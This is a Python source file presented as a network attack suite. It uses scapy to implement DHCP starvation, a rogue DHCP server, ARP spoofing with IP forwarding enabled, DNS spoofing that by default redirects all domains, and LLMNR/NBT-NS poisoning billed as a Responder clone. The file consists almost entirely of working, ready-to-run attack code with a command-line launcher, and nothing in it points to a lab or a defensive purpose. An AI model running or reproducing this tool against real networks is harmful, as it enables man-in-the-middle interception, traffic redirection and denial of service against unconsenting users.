#!/usr/bin/env python3
# ============================================================
# ABJSEC Network Attack Suite
# DHCP Starvation, DNS Spoofing, ARP Spoofing, LLMNR/NBT-NS
# (Responder clone)
# ============================================================
import socket
import struct
import os
import sys
import time
import threading
import random
import argparse
from scapy.all import *  # type: ignore
from scapy.layers.dhcp import *
from scapy.layers.dns import *
from scapy.layers.netbios import *
from scapy.layers.llmnr import *

conf.verb = 0

class NetworkAttacks:
    def __init__(self, iface: str = "eth0"):
        self.iface = iface
        self.running = False
    
    # ─── DHCP Starvation ───
    def dhcp_starvation(self, server_ip: str = None, count: int = 100):
        """Exhaust DHCP pool by requesting all addresses"""
        print(f"[*] DHCP Starvation - exhausting IP pool")
        
        for i in range(count):
            # Generate random MAC
            mac = f"02:00:00:{random.randint(0,255):02x}:{random.randint(0,255):02x}:{random.randint(0,255):02x}"
            client_ip = f"0.0.0.{random.randint(1,254)}"
            xid = random.randint(1, 0xFFFFFFFF)
            
            # Build DHCP Discover
            dhcp = (Ether(dst="ff:ff:ff:ff:ff:ff", src=mac) /
                    IP(src=client_ip, dst="255.255.255.255") /
                    UDP(sport=68, dport=67) /
                    BOOTP(chaddr=[int(x,16) for x in mac.split(':')], xid=xid) /
                    DHCP(options=[("message-type", "discover"), "end"]))
            
            sendp(dhcp, iface=self.iface, verbose=False)
            
            if i % 10 == 0:
                print(f"  [{i}/{count}] DHCP Discover sent")
        
        print(f"[+] DHCP starvation complete: {count} requests sent")
    
    # ─── DHCP Rogue Server ───
    def dhcp_rogue_server(self, gateway: str, dns: str = "8.8.8.8", 
                          pool_start: str = "192.168.1.100", pool_end: str = "192.168.1.200",
                          subnet: str = "255.255.255.0", domain: str = "abjsec.local",
                          capture_creds: bool = True):
        """Run rogue DHCP server"""
        print(f"[*] Starting rogue DHCP server on {self.iface}")
        print(f"    Gateway: {gateway}, DNS: {dns}")
        print(f"    Pool: {pool_start} - {pool_end}")
        
        def handle_dhcp(pkt):
            if DHCP in pkt and pkt[DHCP].options[0][1] == 1:  # Discover
                # Send DHCP Offer
                client_mac = pkt[Ether].src
                offered_ip = self._next_ip(pool_start, pool_end)
                
                # Build response
                dhcp_offer = (Ether(dst=client_mac, src=get_if_hwaddr(self.iface)) /
                             IP(src=gateway, dst="255.255.255.255") /
                             UDP(sport=67, dport=68) /
                             BOOTP(op=2, chaddr=[int(x,16) for x in client_mac.split(':')],
                                   yiaddr=offered_ip, siaddr=gateway, xid=pkt[BOOTP].xid) /
                             DHCP(options=[("message-type", "offer"),
                                          ("subnet_mask", subnet),
                                          ("router", gateway),
                                          ("name_server", dns),
                                          ("domain", domain),
                                          ("lease_time", 86400),
                                          ("renewal_time", 43200),
                                          ("rebinding_time", 75600),
                                          "end"]))
                
                sendp(dhcp_offer, iface=self.iface, verbose=False)
                
                if capture_creds and DNS in pkt:
                    # Capture DNS queries for credential harvesting
                    print(f"  [DNS] {pkt[DNS].qd.qname.decode(errors='replace')}")
            
            elif DHCP in pkt and pkt[DHCP].options[0][1] == 3:  # Request
                # Send DHCP ACK
                client_mac = pkt[Ether].src
                requested_ip = pkt[BOOTP].yiaddr
                
                dhcp_ack = (Ether(dst=client_mac, src=get_if_hwaddr(self.iface)) /
                           IP(src=gateway, dst="255.255.255.255") /
                           UDP(sport=67, dport=68) /
                           BOOTP(op=2, chaddr=[int(x,16) for x in client_mac.split(':')],
                                 yiaddr=requested_ip, siaddr=gateway, xid=pkt[BOOTP].xid) /
                           DHCP(options=[("message-type", "ack"),
                                        ("subnet_mask", subnet),
                                        ("router", gateway),
                                        ("name_server", dns),
                                        ("domain", domain),
                                        ("lease_time", 86400),
                                        "end"]))
                
                sendp(dhcp_ack, iface=self.iface, verbose=False)
                print(f"  [+] DHCP ACK: {requested_ip} -> {client_mac}")
        
        self.running = True
        print("[*] Sniffing for DHCP requests...")
        try:
            sniff(iface=self.iface, prn=handle_dhcp, store=False,
                  filter="udp and (port 67 or port 68)", stop_filter=lambda x: not self.running)
        except KeyboardInterrupt:
            self.running = False
    
    def _next_ip(self, start: str, end: str):
        """Generate next IP (simplified)"""
        import ipaddress
        start_int = int(ipaddress.IPv4Address(start))
        end_int = int(ipaddress.IPv4Address(end))
        return str(ipaddress.IPv4Address(random.randint(start_int, end_int)))
    
    # ─── ARP Spoofing ───
    def arp_spoof(self, target_ip: str, gateway_ip: str, enable_ip_forward: bool = True):
        """ARP spoofing attack"""
        if enable_ip_forward:
            if os.name == 'posix':
                os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
            print("[*] IP forwarding enabled")
        
        print(f"[*] ARP spoofing: {target_ip} <-> {gateway_ip}")
        
        target_mac = self._get_mac(target_ip)
        gateway_mac = self._get_mac(gateway_ip)
        our_mac = get_if_hwaddr(self.iface)
        
        if not target_mac:
            print(f"[-] Could not resolve {target_ip}")
            return
        if not gateway_mac:
            print(f"[-] Could not resolve {gateway_ip}")
            return
        
        print(f"    {target_ip} -> {target_mac}")
        print(f"    {gateway_ip} -> {gateway_mac}")
        
        def arp_loop():
            while self.running:
                # Tell target we are the gateway
                sendp(Ether(dst=target_mac, src=our_mac) /
                      ARP(op=2, hwsrc=our_mac, psrc=gateway_ip,
                          hwdst=target_mac, pdst=target_ip),
                      iface=self.iface, verbose=False)
                
                # Tell gateway we are the target
                sendp(Ether(dst=gateway_mac, src=our_mac) /
                      ARP(op=2, hwsrc=our_mac, psrc=target_ip,
                          hwdst=gateway_mac, pdst=gateway_ip),
                      iface=self.iface, verbose=False)
                
                time.sleep(2)
        
        self.running = True
        thread = threading.Thread(target=arp_loop, daemon=True)
        thread.start()
        
        print("[*] ARP spoofing running (Ctrl+C to stop)")
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.running = False
            self._restore_arp(target_ip, gateway_ip, target_mac, gateway_mac)
    
    def _get_mac(self, ip: str) -> str:
        """Get MAC address for IP"""
        try:
            # Send ARP request
            pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=ip)
            resp = srp1(pkt, iface=self.iface, timeout=3, verbose=False)
            if resp:
                return resp[Ether].src
        except:
            pass
        return None
    
    def _restore_arp(self, target_ip: str, gateway_ip: str, 
                     target_mac: str, gateway_mac: str):
        """Restore ARP tables"""
        our_mac = get_if_hwaddr(self.iface)
        
        # Restore target
        sendp(Ether(dst=target_mac, src=gateway_mac) /
              ARP(op=2, hwsrc=gateway_mac, psrc=gateway_ip,
                  hwdst=target_mac, pdst=target_ip),
              iface=self.iface, count=5, verbose=False)
        
        # Restore gateway
        sendp(Ether(dst=gateway_mac, src=target_mac) /
              ARP(op=2, hwsrc=target_mac, psrc=target_ip,
                  hwdst=gateway_mac, pdst=gateway_ip),
              iface=self.iface, count=5, verbose=False)
        
        print("[+] ARP tables restored")
    
    # ─── DNS Spoofing ───
    def dns_spoof(self, spoof_file: str = None, domain_map: dict = None):
        """DNS spoofing (requires ARP spoofing)"""
        rules = {}
        
        if spoof_file and os.path.exists(spoof_file):
            with open(spoof_file) as f:
                for line in f:
                    if ' ' in line:
                        domain, ip = line.strip().split()
                        rules[domain] = ip
        
        if domain_map:
            rules.update(domain_map)
        
        if not rules:
            rules = {"*": "192.168.1.1"}  # Redirect all to our IP
        
        print(f"[*] DNS spoofing with {len(rules)} rules")
        
        def handle_dns(pkt):
            if DNS in pkt and pkt[UDP].dport == 53:
                # Intercept DNS query
                query = pkt[DNS].qd.qname.decode(errors='replace').rstrip('.')
                spoof_ip = None
                
                # Check rules
                for domain, ip in rules.items():
                    if domain == "*" or domain in query or query.endswith(domain):
                        spoof_ip = ip
                        break
                
                if spoof_ip:
                    # Build spoofed response
                    response = (Ether(src=get_if_hwaddr(self.iface), dst=pkt[Ether].src) /
                               IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                               UDP(sport=53, dport=pkt[UDP].sport) /
                               DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                   an=DNSRR(rrname=pkt[DNS].qd.qname, type='A',
                                            rdata=spoof_ip, ttl=60)))
                    
                    sendp(response, iface=self.iface, verbose=False)
                    print(f"  [DNS] {query} -> {spoof_ip}")
        
        print("[*] Sniffing for DNS queries...")
        self.running = True
        try:
            sniff(iface=self.iface, prn=handle_dns, store=False,
                  filter="udp port 53", stop_filter=lambda x: not self.running)
        except KeyboardInterrupt:
            self.running = False
    
    # ─── LLMNR/NBT-NS Poisoning (Responder Clone) ───
    def llmnr_nbtns_poison(self):
        """LLMNR and NBT-NS poisoning"""
        print(f"[*] LLMNR/NBT-NS poisoning on {self.iface}")
        
        our_ip = get_if_addr(self.iface)
        
        def handle_llmnr(pkt):
            if LLMNRQuery in pkt:
                query = pkt[LLMNRQuery].qd.qname.decode(errors='replace').rstrip('.')
                print(f"  [LLMNR] {query}")
                
                # Spoof response
                resp = (Ether(src=get_if_hwaddr(self.iface), dst=pkt[Ether].src) /
                       IP(src=our_ip, dst=pkt[IP].src) /
                       UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                       DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                           an=DNSRR(rrname=pkt[DNS].qd.qname, type='A',
                                    rdata=our_ip, ttl=300)))
                
                sendp(resp, iface=self.iface, verbose=False)
                print(f"  [+] Poisoned LLMNR: {query} -> {our_ip}")
        
        def handle_nbtns(pkt):
            if NBTSession in pkt or NBTDatagram in pkt:
                # NBT-NS poisoning
                if NBTDatagram in pkt:
                    query = pkt[NBTDatagram].payload
                    print(f"  [NBT-NS] Query received")
                    
                    # Send spoofed response
                    resp = (Ether(src=get_if_hwaddr(self.iface), dst=pkt[Ether].src) /
                           IP(src=our_ip, dst=pkt[IP].src) /
                           UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                           NBTDatagram())
                    
                    sendp(resp, iface=self.iface, verbose=False)
        
        self.running = True
        try:
            sniff(iface=self.iface, prn=lambda p: handle_llmnr(p) or handle_nbtns(p),
                  store=False, filter="udp", stop_filter=lambda x: not self.running)
        except KeyboardInterrupt:
            self.running = False

# ─── Main ───
def main():
    parser = argparse.ArgumentParser(description="ABJSEC Network Attack Suite")
    parser.add_argument('--iface', default='eth0', help='Network interface')
    parser.add_argument('--action', choices=['dhcp-starve', 'dhcp-rogue', 'arp-spoof',
                                            'dns-spoof', 'llmnr-poison'],
                       required=True)
    parser.add_argument('--target', help='Target IP')
    parser.add_argument('--gateway', help='Gateway IP')
    parser.add_argument('--dns', default='8.8.8.8', help='DNS server')
    parser.add_argument('--domain', help='Domain to spoof')
    parser.add_argument('--ip', help='IP to redirect to')
    
    args = parser.parse_args()
    
    net = NetworkAttacks(args.iface)
    
    if args.action == 'dhcp-starve':
        net.dhcp_starvation()
    elif args.action == 'dhcp-rogue':
        net.dhcp_rogue_server(args.gateway or '192.168.1.1')
    elif args.action == 'arp-spoof':
        if not args.target or not args.gateway:
            print("[-] --target and --gateway required")
            return
        net.arp_spoof(args.target, args.gateway)
    elif args.action == 'dns-spoof':
        rules = {}
        if args.domain and args.ip:
            rules[args.domain] = args.ip
        net.dns_spoof(domain_map=rules)
    elif args.action == 'llmnr-poison':
        net.llmnr_nbtns_poison()

if __name__ == "__main__":
    main()